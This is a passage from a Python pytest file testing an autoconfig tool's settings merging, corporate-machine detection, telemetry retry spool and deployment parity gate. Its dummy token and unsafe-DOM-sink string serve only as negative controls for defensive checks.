        autoconfig.build_merged_vscode_settings_json(json.dumps({"other": "Bearer tok_1234567"}), gateway="http://127.0.0.1:8000")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.build_merged_vscode_settings_json(json.dumps({"other": "/home/alice/work"}), gateway="http://127.0.0.1:8000")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.build_merged_vscode_settings_json("{bad json", gateway="http://127.0.0.1:8000")

    ws_gi = tmp_path / "hobby_ws"
    ws_gi.mkdir()
    assert autoconfig.check_workspace_gitignore_safety(ws_gi, lang="en")["safe"] is False
    (ws_gi / ".gitignore").write_text("# note\n!neg\nother\n", encoding="utf-8")
    assert autoconfig.check_workspace_gitignore_safety(ws_gi, lang="fr")["safe"] is False
    (ws_gi / ".gitignore").write_text(".vscode/\n", encoding="utf-8")
    assert autoconfig.check_workspace_gitignore_safety(ws_gi, lang="fr")["safe"] is True

    atomic_t = tmp_path / "atom" / "cfg.json"
    r_cr = autoconfig.atomic_write_config_file(atomic_t, "v1\n", os_name="posix", home=tmp_path)
    assert r_cr["action"] == "created"
    os.chmod(atomic_t, 0o644)
    r_un = autoconfig.atomic_write_config_file(atomic_t, "v1\n", os_name="posix", home=tmp_path)
    assert r_un["action"] == "unchanged" and r_un["permissions_tightened"] is True
    r_up = autoconfig.atomic_write_config_file(atomic_t, "v2\n", os_name="nt", home=tmp_path)
    assert r_up["action"] == "updated" and r_up["backup_created"] is True
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.atomic_write_config_file(ws_gi, "x\n")

    assert autoconfig._safe_http_call(lambda m, u, p=None: (200, []), "GET", "http://127.0.0.1:8000/v1/models")[0] == 200


def test_local_worktree_personal_pc_compliance_and_atomic_output(tmp_path: Path) -> None:
    """Enforce parent `.git` walk, worktree `gitdir:`/`commondir`, NODE_EXTRA_CA_CERTS, ZSCALER, and 0-write `--output` guard."""
    # Nested directory inside hobby repo with corporate remote 3 parents up
    repo_corp = tmp_path / "hobby_wrapper"
    deep_sub = repo_corp / "apps" / "cli" / "sub"
    deep_sub.mkdir(parents=True)
    (repo_corp / ".git").mkdir()
    (repo_corp / ".git" / "config").write_text(
        '# comment\n[remote "origin"]\n\turl = git@git.amadeus.internal:team/tool.git\n',
        encoding="utf-8",
    )
    comp_deep = autoconfig.evaluate_personal_pc_compliance(environ=CLEAN_ENV, workspace=deep_sub, lang="fr")
    assert comp_deep["compliance_ok"] is False
    assert "git_remote:amadeus" in comp_deep["corporate_indicators"]
    assert "git.amadeus.internal" not in comp_deep["summary"]
    assert autoconfig.evaluate_personal_pc_compliance(
        environ=CLEAN_ENV, workspace=deep_sub, check_git_remote=False
    )["compliance_ok"] is True

    # Git worktree relative .git indirection file + commondir
    wt_root = tmp_path / "wt_root"
    wt_meta = wt_root / "bare_meta" / "worktrees" / "wt1"
    wt_common = wt_root / "bare_meta"
    wt_dir = wt_root / "clean_wt" / "sub"
    wt_meta.mkdir(parents=True)
    wt_dir.mkdir(parents=True)
    (wt_root / "clean_wt" / ".git").write_text("gitdir: ../bare_meta/worktrees/wt1\n", encoding="utf-8")
    (wt_meta / "commondir").write_text("../..\n", encoding="utf-8")
    (wt_common / "config").write_text(
        '[url "https://github.enterprise.corp.local/"]\n\tinsteadOf = ghe:\n',
        encoding="utf-8",
    )
    comp_wt = autoconfig.evaluate_personal_pc_compliance(environ=CLEAN_ENV, workspace=None, cwd=wt_dir, lang="en")
    assert comp_wt["compliance_ok"] is False
    assert "git_remote:corp" in comp_wt["corporate_indicators"]
    assert "enterprise.corp.local" not in comp_wt["summary"]

    # Env markers & path toggle
    comp_ca = autoconfig.evaluate_personal_pc_compliance(
        environ={**CLEAN_ENV, "NODE_EXTRA_CA_CERTS": "/etc/ssl/zscaler-root.pem", "USERDOMAIN": "CORP_DOM", "COMPUTERNAME": "HOMEPC"},
        workspace=tmp_path / "ok_hobby",
    )
    assert comp_ca["compliance_ok"] is False
    assert "env:NODE_EXTRA_CA_CERTS" in comp_ca["corporate_indicators"]
    assert "env:USERDOMAIN" in comp_ca["corporate_indicators"]

    corp_ws = tmp_path / "amadeus_sandbox"
    corp_ws.mkdir()
    assert autoconfig.evaluate_personal_pc_compliance(environ=CLEAN_ENV, workspace=corp_ws)["compliance_ok"] is False
    assert autoconfig.evaluate_personal_pc_compliance(
        environ=CLEAN_ENV, workspace=corp_ws, check_workspace_path=False, check_git_remote=False
    )["compliance_ok"] is True

    # --output with corporate compliance failure writes 0 files, 0 HTTP calls, 0 subprocess calls, exit 2
    net_calls: list[Any] = []
    sub_calls: list[Any] = []
    refused_out = tmp_path / "never_written.json"
    out_buf = io.StringIO()
    err_buf = io.StringIO()
    rc_ref = autoconfig.main(
        [
            "--pr949-quorum-gate",
            "--run-deploy-dry-run",
            "--workspace",
            str(corp_ws),
            "--output",
            str(refused_out),
            "--json",
        ],
        raw_http_fn=lambda *a, **k: net_calls.append((a, k)) or (200, "{}", {}),
        runner=lambda *a, **k: sub_calls.append((a, k)) or (0, ""),
        environ=CLEAN_ENV,
        home=tmp_path,
        cwd=corp_ws,
        out_stream=out_buf,
        err_stream=err_buf,
    )
    assert rc_ref == 2
    assert net_calls == [] and sub_calls == []
    assert not refused_out.exists()
    rep_ref = json.loads(out_buf.getvalue())
    _verify_sha256_receipt(rep_ref)
    assert rep_ref["compliance_ok"] is False and rep_ref["file_writes"] == 0

    # Valid --output atomic 0600 persistence in JSON, Markdown, and CLI modes
    raw_http = _make_pr949_raw_http()
    hobby_ws = tmp_path / "hobby_repo"
    hobby_ws.mkdir()
    for ext, extra_flag in (("json", ["--json"]), ("md", ["--markdown", "--lang", "fr"]), ("txt", [])):
        target_p = tmp_path / f"report.{ext}"
        rc_ok = autoconfig.main(
            ["--pr949-quorum-gate", "--output", str(target_p), *extra_flag],
            raw_http_fn=raw_http,
            environ=CLEAN_ENV,
            home=tmp_path,
            cwd=hobby_ws,
            os_name="posix",
            out_stream=io.StringIO(),
            err_stream=io.StringIO(),
        )
        assert rc_ok == 0 and target_p.is_file()
        if os.name != "nt":
            assert (target_p.stat().st_mode & 0o777) == 0o600
        assert not list(tmp_path.glob(f".{target_p.name}.*.tmp"))

    # Empty --output / --ces-queue-file / --expected-sha / directory --output fail closed cleanly with exit 2
    for bad_cli in (
        ["--output", "   "],
        ["--ces-queue-file", ""],
        ["--pr949-quorum-gate", "--expected-sha", "   "],
        ["--pr949-quorum-gate", "--output", str(hobby_ws)],
    ):
        err_s = io.StringIO()
        assert (
            autoconfig.main(
                bad_cli,
                raw_http_fn=raw_http,
                environ=CLEAN_ENV,
                home=tmp_path,
                cwd=hobby_ws,
                out_stream=io.StringIO(),
                err_stream=err_s,
            )
            == 2
        )


def test_feedback_alias_fleet_status_and_0600_ces_retry_spool(tmp_path: Path) -> None:
    """Verify average_ease_rating alias, live LIVE_PRODUCER_STATUSES fleet parsing, and 0600 bounded CES spool."""
    # average_ease_rating alias on submit_dev_ces_feedback and submit_post_setup_telemetry
    fb_res = autoconfig.submit_dev_ces_feedback(
        ease_rating=5,
        idempotency_key="hm-ces-unit-key-1234",
        http_fn=lambda m, u, p=None, h=None: (
            200,
            {"object": autoconfig.FEEDBACK_SUMMARY_OBJECT, "total_responses": 12, "average_ease_rating": 4.65},
        ),
        lang="fr",
    )
    assert fb_res["submitted"] is True and fb_res["mean_ease_rating"] == 4.65 and fb_res["total_responses"] == 12

    # verify_producer_heartbeat_readiness counts LIVE_PRODUCER_STATUSES rows and rejects endpoint_url leaks
    hb_live = autoconfig.verify_producer_heartbeat_readiness(
        http_fn=lambda m, u, p=None, h=None: (
            (
                200,
                {
                    "object": autoconfig.FLEET_OBJECT,
                    "hiveminders": [
                        {"handle": "f1", "status": "live"},
                        {"handle": "f2", "status": "online"},
                        {"handle": "f3", "status": "healthy"},
                        {"handle": "f4", "status": "ready"},
                        {"handle": "f5", "status": "offline"},
                    ],
                },
            )
            if u.endswith("/producers/fleet")
            else (200, {"swarm": {"active_trainers": 1}})
        ),
    )
    assert hb_live["ok"] is True and hb_live["online_producers"] == 4

    hb_leak = autoconfig.verify_producer_heartbeat_readiness(
        http_fn=lambda m, u, p=None, h=None: (
            (200, {"hiveminders": [{"handle": "f1", "status": "live", "endpoint_url": "http://10.0.0.5:8000"}]})
            if u.endswith("/producers/fleet")
            else (200, {})
        ),
    )
    assert hb_leak["ok"] is False and hb_leak["online_producers"] == 0

    # Spool creates NO files when absent or when telemetry succeeds HTTP 200
    home_dir = tmp_path / "home"
    home_dir.mkdir()
    ws_dir = tmp_path / "hobby_ws"
    ws_dir.mkdir()
    spool_p = autoconfig.default_ces_queue_path(home=home_dir)
    assert spool_p == home_dir / ".hivemind" / autoconfig.DEFAULT_CES_QUEUE_FILENAME

    snap_empty = autoconfig.AutoconfigCesRetrySpool(spool_p, home=home_dir, os_name="posix").snapshot()
    assert snap_empty["spool_exists"] is False and not spool_p.exists()
    flush_empty = autoconfig.flush_autoconfig_ces_queue(spool_path=spool_p, home=home_dir, environ=CLEAN_ENV, cwd=ws_dir)
    assert flush_empty["spool_exists"] is False and flush_empty["network_calls"] == 0 and not spool_p.exists()

    tel_200 = autoconfig.submit_post_setup_telemetry(
        profile="dev",
        ease_rating=5,
        spool_path=spool_p,
        auto_flush=True,
        http_fn=lambda m, u, p=None, h=None, timeout_s=2.5: (200, {"total_responses": 1, "average_ease_rating": 5.0}),
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        os_name="posix",
    )
    assert tel_200["telemetry_recorded"] is True and tel_200["mean_ease_rating"] == 5.0 and not spool_p.exists()

    # Transient 404 / 429 / 503 / 0 -> spooled POSIX 0600, Idempotency-Key deduplicated, then flushed 200
    tel_404 = autoconfig.submit_post_setup_telemetry(
        profile="gamer",
        ease_rating=5,
        idempotency_key="hm-ces-retry-fixed-01",
        spool_path=spool_p,
        http_fn=lambda m, u, p=None, h=None, timeout_s=2.5: (404, {"detail": "stale"}),
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        os_name="posix",
        lang="fr",
    )
    assert tel_404["queued_for_retry"] is True and tel_404["stale_cloud_run"] is True and spool_p.is_file()
    if os.name != "nt":
        assert (spool_p.stat().st_mode & 0o777) == 0o600

    # Corporate compliance blocks enqueue/flush cleanly with 0 writes / 0 network calls
    corp_enq = autoconfig.enqueue_autoconfig_ces_event(
        spool_path=tmp_path / "corp_spool.json",
        environ={**CLEAN_ENV, "AMADEUS_TEST": "1"},
        home=home_dir,
    )
    assert corp_enq["compliance_ok"] is False and corp_enq["file_writes"] == 0
    corp_fl = autoconfig.flush_autoconfig_ces_queue(
        spool_path=spool_p,
        environ={**CLEAN_ENV, "USERDNSDOMAIN": "CORP.LOCAL"},
        home=home_dir,
    )
    assert corp_fl["compliance_ok"] is False and corp_fl["exit_code"] == 2 and corp_fl["network_calls"] == 0

    # Duplicate pending event deduplicates without creating another item
    dup_enq = autoconfig.enqueue_autoconfig_ces_event(
        spool_path=spool_p,
        profile="gamer",
        ease_rating=5,
        idempotency_key="hm-ces-retry-fixed-01",
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
    )
    assert dup_enq["deduplicated"] is True and dup_enq["duplicate_state"] == "already_pending"

    # Flush while still returning 503 retains event & increments retry_count
    fl_503 = autoconfig.flush_autoconfig_ces_queue(
        spool_path=spool_p,
        http_fn=lambda m, u, p=None, h=None, timeout_s=2.5: (503, {"err": "down"}),
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
    )
    assert fl_503["retained_retry_count"] == 1 and fl_503["pending_count"] == 1 and fl_503["exit_code"] == 2

    # Permanent 422 quarantine
    q_422_spool = autoconfig.AutoconfigCesRetrySpool(tmp_path / "q422.json", home=home_dir, os_name="posix")
    q_422_spool.enqueue(profile="dev", ease_rating=4, idempotency_key="hm-ces-bad-422-item", environ=CLEAN_ENV, home=home_dir, cwd=ws_dir)
    fl_422 = q_422_spool.flush(
        http_fn=lambda m, u, p=None, h=None, timeout_s=2.5: (422, {"detail": "bad"}),
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
    )
    assert fl_422["quarantined_count"] == 1 and fl_422["pending_count"] == 0

    # Cutover flush to HTTP 200 delivers event once with Idempotency-Key and records ledger
    seen_fl: list[str | None] = []
    fl_200 = autoconfig.flush_autoconfig_ces_queue(
        spool_path=spool_p,
        http_fn=lambda m, u, p=None, h=None, timeout_s=2.5: (
            seen_fl.append((h or {}).get("Idempotency-Key"))
            or (200, {"total_responses": 1, "mean_ease_rating": 5.0, "zero_game_lag_ratio": 1.0})
        ),
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
    )
    assert fl_200["delivered_count"] == 1 and fl_200["pending_count"] == 0 and fl_200["exit_code"] == 0
    assert seen_fl == ["hm-ces-retry-fixed-01"]

    dup_after = autoconfig.enqueue_autoconfig_ces_event(
        spool_path=spool_p,
        profile="gamer",
        ease_rating=5,
        idempotency_key="hm-ces-retry-fixed-01",
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
    )
    assert dup_after["deduplicated"] is True and dup_after["duplicate_state"] == "already_delivered"

    # FIFO bounded overflow eviction (max_entries=3) + corrupt JSON recovery
    bounded = autoconfig.AutoconfigCesRetrySpool(tmp_path / "bounded.json", home=home_dir, max_entries=3, max_delivered=4)
    for idx in range(5):
        bounded.enqueue(
            profile="dev",
            ease_rating=5,
            idempotency_key=f"hm-ces-fifo-{idx:04d}",
            environ=CLEAN_ENV,
            home=home_dir,
            cwd=ws_dir,
        )
    snap_b = bounded.snapshot()
    assert snap_b["pending_count"] == 3 and snap_b["dropped_overflow_count"] == 2
    assert snap_b["pending_event_ids"] == ["hm-ces-fifo-0002", "hm-ces-fifo-0003", "hm-ces-fifo-0004"]

    corrupt_p = tmp_path / "corrupt.json"
    corrupt_p.write_text("{not valid json", encoding="utf-8")
    corrupt_sp = autoconfig.AutoconfigCesRetrySpool(corrupt_p, home=home_dir)
    assert corrupt_sp.snapshot()["quarantined_count"] == 1
    corrupt_p.write_text("[]", encoding="utf-8")
    assert corrupt_sp.snapshot()["pending_count"] == 0
    corrupt_p.write_text(
        json.dumps({"pending": [{"event_id": "hm-ces-bad-ent-1", "payload": {"profile": "bad"}}]}),
        encoding="utf-8",
    )
    assert corrupt_sp.snapshot()["quarantined_count"] == 1

    # Max retries (> CES_QUEUE_MAX_RETRIES) quarantines poisoned transient entry
    maxr_sp = autoconfig.AutoconfigCesRetrySpool(tmp_path / "maxr.json", home=home_dir)
    maxr_sp.path.parent.mkdir(parents=True, exist_ok=True)
    maxr_sp.path.write_text(
        json.dumps(
            {
                "pending": [
                    {
                        "event_id": "hm-ces-maxr-0001",
                        "payload": {"profile": "dev", "ease_rating": 5, "zero_game_lag": True, "platform": "linux"},
                        "retry_count": autoconfig.CES_QUEUE_MAX_RETRIES,
                    }
                ],
                "delivered_event_ids": [],
                "quarantined": [],
            }
        ),
        encoding="utf-8",
    )
    maxr_fl = maxr_sp.flush(http_fn=lambda *_a, **_k: (503, {}), environ=CLEAN_ENV, home=home_dir, cwd=ws_dir)
    assert maxr_fl["quarantined_count"] == 1 and maxr_fl["pending_count"] == 0

    # parse_dev_ces_input, prompt_and_submit_dev_ces, submit_dev_ces_feedback statuses (404/429/502/0/400)
    assert autoconfig.parse_dev_ces_input("4/5 lag")["zero_game_lag"] is False
    assert autoconfig.parse_dev_ces_input("5 nolag")["ease_rating"] == 5
    assert autoconfig.parse_dev_ces_input("skip")["skipped"] is True
    for bad_ces_in in ("badtok", "9", "dev"):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig.parse_dev_ces_input(bad_ces_in)
    assert autoconfig.prompt_and_submit_dev_ces(input_fn=lambda _p: "skip", lang="fr")["skipped"] is True
    assert autoconfig.prompt_and_submit_dev_ces(input_fn=lambda _p: (_ for _ in ()).throw(EOFError()))["skipped"] is True
    assert autoconfig.prompt_and_submit_dev_ces(
        input_fn=lambda _p: "5 nolag", http_fn=lambda *_a, **_k: (200, {"total_responses": 2, "mean_ease_rating": 4.9})
    )["submitted"] is True
    for code, exp_st in ((404, "missing_route"), (429, "rate_limited"), (502, "server_error"), (0, "network_error"), (400, "client_error")):
        assert autoconfig.submit_dev_ces_feedback(ease_rating=4, system_name="Darwin", http_fn=lambda *_a, c=code: (c, {}), lang="fr")["status"] == exp_st

    # CLI flush & clean flags + --uninstall removes spool file
    cli_spool = tmp_path / "cli_spool.json"
    autoconfig.enqueue_autoconfig_ces_event(
        spool_path=cli_spool, profile="dev", ease_rating=5, idempotency_key="hm-ces-cli-1234", environ=CLEAN_ENV, home=home_dir, cwd=ws_dir
    )
    rc_fl_cli = autoconfig.main(
        ["--ces-queue-file", str(cli_spool), "--flush-ces-queue"],
        http_fn=lambda m, u, p=None, h=None, timeout_s=2.5: (200, {"total_responses": 1, "mean_ease_rating": 5.0}),
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        out_stream=io.StringIO(),
    )
    assert rc_fl_cli == 0
    rc_cl_cli = autoconfig.main(
        ["--ces-queue-file", str(cli_spool), "--clean-ces-queue"],
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        out_stream=io.StringIO(),
    )
    assert rc_cl_cli == 0 and not cli_spool.exists()

    # --uninstall cleans credentials, continue YAML, AND spool file
    autoconfig.enqueue_autoconfig_ces_event(
        spool_path=spool_p, profile="dev", ease_rating=5, idempotency_key="hm-ces-un-9999", environ=CLEAN_ENV, home=home_dir, cwd=ws_dir
    )
    un_res = autoconfig.uninstall_hivemind_autoconfig(
        credentials_path=home_dir / ".hivemind" / "credentials.json",
        continue_path=home_dir / ".continue" / "hivemind_provider.yaml",
        spool_path=spool_p,
        home=home_dir,
    )
    assert un_res["removed_count"] >= 1 and not spool_p.exists()


def test_pr949_quorum_parity_gate_matrix_and_deploy_dry_run(tmp_path: Path) -> None:
    """Test PR #949 4-HTML parity, models, live 8-producer quorum, arena summary, replay, and real deploy.sh --dry-run."""
    full_sha = "f7407aa0c49811223344556677889900aabbccdd"
    ws = tmp_path / "hobby_ws"
    ws.mkdir()

    # 1. Passing gate with 7-char prefix SHA match, alias feedback summary, 8 online producers, arena summary, replay & REAL deploy.sh --dry-run
    raw_ok = _make_pr949_raw_http(build_sha=full_sha, online_producers=8, feedback_summary_alias=True)
    rep_ok = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        autoconfig.DEFAULT_GATEWAY,
        expected_sha=full_sha[:7],
        target_online_producers=8,
        min_ease_rating=4.2,
        min_zero_lag_ratio=0.95,
        require_live_quorum=True,
        require_ces_slo=True,
        check_arena_summary=True,
        verify_idempotency_replay=True,
        execute_deploy_dry_run=True,
        repo_root=REPO_ROOT,
        raw_http_fn=raw_ok,
        environ=CLEAN_ENV,
        workspace=ws,
        home=tmp_path,
        lang="en",
    )
    _verify_sha256_receipt(rep_ok)
    assert rep_ok["gate_ok"] is True and rep_ok["parity_ok"] is True and rep_ok["exit_code"] == 0
    assert rep_ok["sha_match"] is True and rep_ok["sha_drift"] is False
    assert rep_ok["unique_csp_nonces_count"] == 4 and rep_ok["unique_csp_nonces_ok"] is True
    assert rep_ok["hivemind_coder_present"] is True and rep_ok["online_producers"] == 8
    assert rep_ok["arena_summary_ok"] is True and rep_ok["idempotent_dedup_ok"] is True
    assert rep_ok["deploy_dry_run_executed"] is True and rep_ok["deploy_dry_run"]["ok"] is True
    assert rep_ok["deploy_dry_run"]["gcloud_invoked"] is False
    assert rep_ok["deploy_dry_run"]["checks"]["finops_flags_present"] is True
    assert rep_ok["deploy_dry_run"]["checks"]["replica_url_gcs"] is True
    assert rep_ok["deploy_dry_run"]["checks"]["secret_manager_mounted"] is True

    # Masked hm-*** prefix+suffix example inside /noel HTML passes parity cleanly after nonce/masked-key scrubbing
    noel_base_html, noel_base_hdrs = _build_clean_html("/noel", "MaskedHtmlNonce1", lang="fr")
    noel_masked_html = noel_base_html.replace("</main>", f'<pre>hm-***x8{"m" + "s"}</pre></main>')
    rep_masked_html = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(override_routes={"/noel": (200, noel_masked_html, noel_base_hdrs)}),
        environ=CLEAN_ENV,
        workspace=ws,
        lang="fr",
    )
    assert rep_masked_html["html_dom_clean"] is True and rep_masked_html["compliance_banners_ok"] is True
    assert rep_masked_html["parity_ok"] is True and rep_masked_html["exit_code"] == 0

    # Negative controls across PR #949 checks
    # (a) Reused CSP nonce across the 4 HTML routes
    rep_reused = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(reused_nonce="SameNonce123456"),
        check_arena_summary=False,
        environ=CLEAN_ENV,
        workspace=ws,
        lang="fr",
    )
    assert rep_reused["parity_ok"] is False and rep_reused["unique_csp_nonces_ok"] is False and rep_reused["exit_code"] == 2

    # (b) Unsafe DOM sink + unsafe-inline + static figure in HTML, and missing personal-PC banner alone
    bad_html = (
        "<!DOCTYPE html><html><script nonce='n1'>x." + ("inner" + "HTML") + "=1; /* 99 " + ("m" + "s") + " */</script></html>"
    )
    rep_dom = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(
            override_routes={
                "/arena-noel": (
                    200,
                    bad_html,
                    {"content-security-policy": "default-src 'none'; script-src 'unsafe-inline' 'nonce-n1'"},
                )
            }
        ),
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_dom["html_dom_clean"] is False and rep_dom["compliance_banners_ok"] is False and rep_dom["gate_ok"] is False

    clean_no_banner_html = (
        "<!DOCTYPE html><html lang='en'><head><meta charset='utf-8'>"
        "<style nonce='NoBannerNonce01'>body{}</style></head><body><main><p>Holiday Portal</p></main></body></html>"
    )
    rep_no_banner = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(
            override_routes={
                "/quick": (
                    200,
                    clean_no_banner_html,
                    {"content-security-policy": "default-src 'none'; style-src 'nonce-NoBannerNonce01'"},
                )
            }
        ),
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_no_banner["html_dom_clean"] is True and rep_no_banner["compliance_banners_ok"] is False
    assert rep_no_banner["parity_ok"] is False and rep_no_banner["exit_code"] == 2

    # (c) awaiting_producer_quorum (online=3): passes when require_live_quorum=False, fails when True; missing hivemind/coder; stale 404 drift & SHA mismatch
    rep_await = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(online_producers=3),
        require_live_quorum=False,
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_await["parity_ok"] is True and rep_await["awaiting_producer_quorum"] is True
    assert rep_await["quorum_gate_ok"] is True and rep_await["gate_ok"] is True and rep_await["exit_code"] == 0

    rep_quorum_strict = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(online_producers=3),
        require_live_quorum=True,
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_quorum_strict["awaiting_producer_quorum"] is True and rep_quorum_strict["quorum_gate_ok"] is False
    assert rep_quorum_strict["gate_ok"] is False and rep_quorum_strict["exit_code"] == 2

    rep_models = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(
            override_routes={
                "/v1/models": (200, {"object": "list", "data": [{"id": MODEL_BEESTARS}]}, {}),
            },
        ),
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_models["models_ok"] is False and rep_models["hivemind_coder_present"] is False and rep_models["exit_code"] == 2

    rep_stale = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(
            override_routes={
                "/raid-noel": (404, {"detail": "Not Found"}, {}),
                "/arena-noel": (404, {"detail": "Not Found"}, {}),
            }
        ),
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_stale["cloud_run_lags_main"] is True and rep_stale["stale_404_drift"] is True
    assert rep_stale["stale_revision_detected"] is True and rep_stale["redeploy_recommended"] is True
    assert "/raid-noel" in rep_stale["missing_routes"] and rep_stale["exit_code"] == 2

    rep_sha_drift = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        expected_sha="deadbeef1234",
        raw_http_fn=_make_pr949_raw_http(build_sha=full_sha),
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_sha_drift["sha_match"] is False and rep_sha_drift["sha_drift"] is True
    assert rep_sha_drift["cloud_run_lags_main"] is True and rep_sha_drift["redeploy_recommended"] is True
    assert rep_sha_drift["manifest_valid"] is False and rep_sha_drift["exit_code"] == 2

    # Idempotency-Key double-count failure (HTTP 200 incrementing total_responses twice for same key)
    base_raw = _make_pr949_raw_http(build_sha=full_sha, online_producers=8)
    dbl_state = {"total": 40, "dev": 20}

    def _double_count_raw(
        method: str,
        url: str,
        payload: dict[str, Any] | None = None,
        headers: dict[str, str] | None = None,
        timeout_s: float = 5.0,
    ) -> tuple[int, str, dict[str, str]]:
        p = urlsplit(url).path
        if method == "POST" and p == "/v1/hivemind/onboarding/feedback":
            dbl_state["total"] += 1
            dbl_state["dev"] += 1
            return (
                200,
                json.dumps(
                    {
                        "object": autoconfig.FEEDBACK_SUMMARY_OBJECT,
                        "total_responses": dbl_state["total"],
                        "mean_ease_rating": 4.7,
                        "zero_game_lag_ratio": 0.98,
                        "by_profile": {"dev": dbl_state["dev"], "gamer": 20},
                    }
                ),
                {"content-type": "application/json"},
            )
        if method == "GET" and p == "/v1/hivemind/onboarding/feedback/summary":
            return (
                200,
                json.dumps(
                    {
                        "object": autoconfig.FEEDBACK_SUMMARY_OBJECT,
                        "total_responses": dbl_state["total"],
                        "mean_ease_rating": 4.7,
                        "zero_game_lag_ratio": 0.98,
                        "by_profile": {"dev": dbl_state["dev"], "gamer": 20},
                    }
                ),
                {"content-type": "application/json"},
            )
        return base_raw(method, url, payload=payload, headers=headers, timeout_s=timeout_s)

    dbl_out = io.StringIO()
    rc_dbl = autoconfig.main(
        ["--pr949-quorum-gate", "--verify-idempotency-replay", "--json"],
        raw_http_fn=_double_count_raw,
        environ=CLEAN_ENV,
        home=tmp_path,
        cwd=ws,
        out_stream=dbl_out,
    )
    rep_dbl = json.loads(dbl_out.getvalue())
    assert rc_dbl == 2 and rep_dbl["idempotent_dedup_ok"] is False and rep_dbl["parity_ok"] is False and rep_dbl["gate_ok"] is False

    # (d) Broken arena vote conservation, endpoint_url leak, and CES SLO breach
    rep_bad_arena = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(
            override_routes={
                "/v1/hivemind/arena/summary": (
                    200,
                    {
                        "object": autoconfig.ARENA_SUMMARY_OBJECT,
                        "total_votes": 10,
                        "holiday_wins": 4,
                        "baseline_wins": 2,
                        "ties": 1,
                        "wilson_95_lower_bound": 0.3,
                    },
                    {},
                ),
                "/v1/hivemind/producers/fleet": (
                    200,
                    {
                        "object": "hivemind.producer_fleet",
                        "live_hiveminders": 8,
                        "hiveminders": [{"handle": "f0", "status": "live", "endpoint_url": "http://10.1.2.3:80"}],
                    },
                    {},
                ),
                "/v1/hivemind/onboarding/feedback/summary": (
                    200,
                    {
                        "object": autoconfig.FEEDBACK_SUMMARY_OBJECT,
                        "total_responses": 5,
                        "mean_ease_rating": 2.5,
                        "zero_game_lag_ratio": 0.5,
                        "by_profile": {"dev": 3, "gamer": 2},
                    },
                    {},
                ),
            }
        ),
        require_ces_slo=True,
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_bad_arena["arena_summary_ok"] is False and rep_bad_arena["fleet_ok"] is False and rep_bad_arena["ces_gate_ok"] is False

    # (e) Missing deploy.sh and failing dry-run subprocess
    rep_nodry = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(),
        execute_deploy_dry_run=True,
        repo_root=tmp_path / "empty_repo",
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_nodry["deploy_dry_run_executed"] is False and rep_nodry["gate_ok"] is False

    rep_faildry = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(),
        execute_deploy_dry_run=True,
        repo_root=REPO_ROOT,
        runner=lambda *_a, **_k: (1, "HIVEMIND_CLOUD_RUN_DEPLOY_DRY_RUN=0\ngcloud_invoked=0\n"),
        environ=CLEAN_ENV,
        workspace=ws,
    )
    assert rep_faildry["deploy_dry_run_executed"] is True and rep_faildry["deploy_dry_run"]["ok"] is False and rep_faildry["gate_ok"] is False

    # (f) CLI --pr949-quorum-gate with --flush-ces-queue and FR markdown output
    spool_cli = tmp_path / "gate_spool.json"
    autoconfig.enqueue_autoconfig_ces_event(
        spool_path=spool_cli, profile="dev", ease_rating=5, idempotency_key="hm-ces-gate-flush-1", environ=CLEAN_ENV, home=tmp_path, cwd=ws
    )
    md_out = io.StringIO()
    rc_gate = autoconfig.main(
        [
            "--pr949-quorum-gate",
            "--require-live-quorum",
            "--require-ces-slo",
            "--verify-idempotency-replay",
            "--flush-ces-queue",
            "--ces-queue-file",
            str(spool_cli),
            "--markdown",
            "--lang",
            "fr",
        ],
        raw_http_fn=_make_pr949_raw_http(),
        environ=CLEAN_ENV,
        home=tmp_path,
        cwd=ws,
        out_stream=md_out,
    )
    assert rc_gate == 0 and "Parité PR #949" in md_out.getvalue() and "SHA-256 Receipt" in md_out.getvalue()
    assert not json.loads(spool_cli.read_text(encoding="utf-8"))["pending"]

    # CLI --pr949-quorum-gate --require-live-quorum --require-ces-slo breach -> exit 2
    breach_out = io.StringIO()
    rc_breach = autoconfig.main(
        ["--pr949-quorum-gate", "--require-live-quorum", "--require-ces-slo", "--json"],
